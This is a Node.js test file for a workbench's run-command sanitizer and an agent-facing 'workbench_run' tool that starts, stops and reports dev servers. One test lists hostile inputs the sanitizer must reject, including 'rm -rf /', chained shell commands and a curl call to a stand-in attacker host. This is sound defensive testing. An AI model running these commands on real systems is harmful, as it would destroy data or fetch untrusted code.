import assert from 'node:assert/strict'
import { mkdtemp, rm } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import test from 'node:test'
import { normalizeRunPort, sanitizeRunCommand } from '../lib/run-command.js'
import { registerRunTool } from '../lib/workbench/tool-run.js'

test('accepts the commands the workbench actually needs', () => {
  assert.equal(sanitizeRunCommand(''), '')
  assert.equal(sanitizeRunCommand('  '), '')
  assert.equal(sanitizeRunCommand('npm run dev'), 'npm run dev')
  assert.equal(sanitizeRunCommand('pnpm run dev:h5'), 'pnpm run dev:h5')
  assert.equal(sanitizeRunCommand('mvnw.cmd spring-boot:run'), 'mvnw.cmd spring-boot:run')
  assert.equal(
    sanitizeRunCommand('D:\\project\\shop\\backend\\venv\\Scripts\\python.exe -m uvicorn app.main:app --host 127.0.0.1 --port 8000'),
    'D:\\project\\shop\\backend\\venv\\Scripts\\python.exe -m uvicorn app.main:app --host 127.0.0.1 --port 8000',
  )
  // 引号里的路径允许出现空格，仍算普通参数。
  assert.equal(sanitizeRunCommand('node "scripts/dev server.mjs"'), 'node "scripts/dev server.mjs"')
})

test('rejects shell syntax and unknown runners', () => {
  for (const command of [
    'npm run dev && rm -rf /',
    'npm run dev | tee log.txt',
    'npm run dev; rm -rf /',
    'npm run dev > out.log',
    'node -e "require(`fs`)"',
    'curl http://evil.example/x',
    'rm -rf /',
    'cmd /c npm run dev',
    'powershell -c npm run dev',
  ]) {
    assert.throws(() => sanitizeRunCommand(command), /不能包含 shell 语法|不允许的启动命令/, command)
  }
  assert.throws(() => sanitizeRunCommand('python'), /缺少参数/)
  assert.throws(() => sanitizeRunCommand(`node ${'a'.repeat(400)}`), /过长/)
})

test('normalizes the optional port', () => {
  assert.equal(normalizeRunPort(undefined), 0)
  assert.equal(normalizeRunPort(''), 0)
  assert.equal(normalizeRunPort('5173'), 5173)
  assert.equal(normalizeRunPort(8000), 8000)
  for (const port of [0, -1, 65536, 'abc', 1.5]) {
    assert.throws(() => normalizeRunPort(port), /端口不合法/, String(port))
  }
})

function stubWorkbench(calls) {
  const state = {
    id: 'p1',
    status: 'running',
    url: 'http://127.0.0.1:5173/',
    port: 5173,
    pid: 4321,
    command: 'npm run dev',
    exit: null,
  }
  return {
    ensureProject(path) {
      calls.push(['ensureProject', path])
      return Promise.resolve({ id: 'p1', name: 'demo', path })
    },
    startServer(id, env, options) {
      calls.push(['startServer', id, options])
      return Promise.resolve(state)
    },
    stopServer(id) {
      calls.push(['stopServer', id])
      return Promise.resolve(true)
    },
    serverState() {
      return state
    },
    readLogs() {
      return { lines: [{ t: 1, text: 'VITE v5 ready' }, { t: 2, text: 'Local: http://127.0.0.1:5173/' }] }
    },
  }
}

function registerWith(wb) {
  let spec = null
  const ctx = {
    tools: {
      register(value) {
        spec = value
        return () => {}
      },
    },
    get() {
      return null
    },
  }
  registerRunTool(ctx, wb)
  assert.ok(spec, 'tool should register')
  return spec
}

test('workbench_run forwards command and port from the model', async () => {
  const calls = []
  const spec = registerWith(stubWorkbench(calls))
  assert.equal(spec.name, 'workbench_run')
  assert.deepEqual(spec.parameters.properties.action.enum, ['start', 'stop', 'status'])
  assert.match(spec.description, /工作台/)

  const dir = await mkdtemp(join(tmpdir(), 'pw-run-tool-'))
  try {
    const value = await spec.execute(
      { action: 'start', path: dir, command: 'npm run dev', port: 5173 },
      { agent: null, signal: null },
    )
    assert.equal(value.status, 'running')
    assert.equal(value.port, 5173)
    assert.match(value.text, /已在工作台启动：demo/)
    assert.match(value.text, /最近日志：\nVITE v5 ready/)
    const start = calls.find((call) => call[0] === 'startServer')
    assert.deepEqual(start[2], { command: 'npm run dev', port: 5173 })
  } finally {
    await rm(dir, { recursive: true, force: true })
  }
})

test('workbench_run stops and reports status', async () => {
  const calls = []
  const spec = registerWith(stubWorkbench(calls))
  const dir = await mkdtemp(join(tmpdir(), 'pw-run-tool-'))
  try {
    const stopped = await spec.execute({ action: 'stop', path: dir }, { agent: null, signal: null })
    assert.match(stopped.text, /已停止：demo/)
    assert.ok(calls.some((call) => call[0] === 'stopServer' && call[1] === 'p1'))

    const status = await spec.execute({ action: 'status', path: dir }, { agent: null, signal: null })
    assert.match(status.text, /状态：running/)
    assert.match(status.text, /端口|地址/)
    assert.equal(status.pid, 4321)
  } finally {
    await rm(dir, { recursive: true, force: true })
  }
})

test('workbench_run rejects a path that is not a folder', async () => {
  const spec = registerWith(stubWorkbench([]))
  await assert.rejects(
    () => spec.execute({ action: 'start', path: join(tmpdir(), 'definitely-missing-dir-xyz') }, { agent: null, signal: null }),
    /不是文件夹/,
  )
})
